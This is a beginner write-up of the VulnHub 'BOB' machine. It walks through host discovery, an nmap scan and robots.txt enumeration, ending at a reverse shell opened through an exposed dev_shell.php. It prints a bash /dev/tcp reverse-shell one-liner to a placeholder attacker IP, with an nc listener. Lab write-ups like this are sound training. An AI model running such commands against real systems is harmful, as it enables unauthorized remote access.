
# BOB - VulnHub Write-up

> **Platform:** VulnHub  
> **Difficulty:** Beginner  
> **Operating System:** Linux  

---

## 1. Machine Overview

### Description
The Milburg High school Server has just been attacked, the IT staff have taken down their windows server and are now setting up a Linux server running Debian. Could there a few weak points in the new unfinished server?

Your Goal is to get the flag in /
Hints: Remember to look for hidden info/files

---
## 2. Reconnaissance

The first stage of the assessment consisted of identifying the target machine in the local network and gathering information about its potential exposed services.
### 2.1 Host Discovery

To identify the target on the network, Netdiscover was used to perform ARP-based host discovery. 
This tool allows us to identify active devices within a local network by sending ARP requests and collecting their responses. It also provides useful information such as IP and MAC addresses.

**Command:**

```
netdiscover -r 192.168.1.0/24
```

**Findings:**
 ![[Pasted image 20261220133450.png]]

After analyzing the results, the target was identified with the following IP and MAC address:

- 192.168.1.25
- 08:00:27:03:42:2b
### 2.2 Port Scanning

Nmap was used to perform a comprehensive scan of the target, aiming to identify open ports, running services, their versions and potential security issues.

**Command:**

```
nmap -p- -sS -sC -sV --min-rate=5000 -n -Pn 192.168.1.25 -oN bob_scan.txt
```

**Command breakdown**

|    Parameter    | Description                                                                                                                                                           |
| :-------------: | :-------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
|       -p-       | Scans all TCP ports, rather than only the most common ports                                                                                                           |
|       -sS       | Performs a TCP SYN scan, also known as a half-open scan. It sends SYN packets and analyzes the responses without completing the full TCP handshake in the usual case. |
|       -sC       | Executes Nmap's default set of NSE scripts to gather additional information about the detected services.                                                              |
|       -sV       | Attempts to identify the versions of the services running on the open ports.                                                                                          |
| --min-rate=5000 | Attempts to maintain a minimum packet sending rate of 5,000 packets per second.                                                                                       |
|       -n        | Disables DNS resolution, avoiding delays caused by reverse DNS lookups.                                                                                               |
|       -Pn       | Skips host discovery and treats the target as online, even if it does not respond to the usual host discovery probes.                                                 |

### **2.3 Results:**

![[Pasted image 20261220134414.png]]

As a result of the scan, two open ports were identified. Port **80**, hosting a web service, and port **25468** running SSH service.

---
## 3. Enumeration

After reviewing the Nmap scan results, further investigation of port **80** was carried about. The scan output revealed a robots.txt file containing four different entries.

- login.php
- dev_shell.php
- lat_memo.hmtl
- passwords.html

![[Pasted image 20261220172926.png]]

After reviewing the entries listed in the `robots.txt` file, several interesting paths were identified. One of them, `/lat_memo.html`, contains a note written by Bob indicating potential security vulnerabilities related to an unprotected web shell.

![[Pasted image 20261220173343.png]]

This note indicates that the investigation should focus on the **/dev_shell.php** endpoint.
After executing the `whoami` command and confirming that it worked correctly, an attempt was made to obtain a reverse shell using Bash.

![[Pasted image 20261220174232.png]]

To establish the reverse shell, the first step is to execute the following command in the attacker's terminal:

```
nc -lnvp 4444
```

The following command is entered into the Dev Shell interface:

```
bash -c 'bash -i >& /dev/tcp/<ATTACKER-IP>/<PORT> 0>&1'
```

![[Pasted image 20261220175332.png]]
![[Pasted image 20261220175348.png]]